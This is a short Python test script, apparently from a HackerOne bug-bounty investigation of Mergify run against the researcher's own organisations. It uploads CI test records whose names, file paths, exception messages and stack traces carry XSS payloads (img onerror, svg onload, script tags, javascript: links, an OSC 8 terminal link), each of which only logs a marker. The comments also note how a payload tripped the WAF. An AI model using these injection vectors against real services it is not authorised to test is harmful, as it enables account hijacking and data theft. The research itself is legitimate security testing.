"""T4b: igual que T4 pero con nombre de job limpio (el payload en job_name hacía que el WAF bloqueara la vista de detalle).

Investigación HackerOne (programa Mergify) sobre orgs propias. Payloads: solo console.log con marcador.
"""
from t34_upload import exchange, upload


def main() -> None:
    tok = exchange()
    upload(
        tok,
        "T4b",
        [
            ('h1_t4b_name_<img src=x onerror=console.log("h1xss-name")>', {}),
            ("h1_t4b_path", {"code.filepath": 'tests/<svg onload=console.log("h1xss-path")>.py'}),
            (
                "h1_t4b_msg",
                {
                    "exception.message": '**h1md** <img src=x onerror=console.log("h1xss-msg")> '
                    '[h1link](javascript:console.log("h1xss-md"))',
                    "exception.stacktrace": 'Traceback\n<script>console.log("h1xss-trace")</script>\n'
                    '\x1b[31mh1ansi\x1b[0m <a href=javascript:console.log("h1xss-a")>h1a</a>\n'
                    "\x1b]8;;javascript:console.log('h1xss-osc8')\x1b\\h1osc8\x1b]8;;\x1b\\",
                },
            ),
        ],
    )
    print("FIN")


if __name__ == "__main__":
    main()
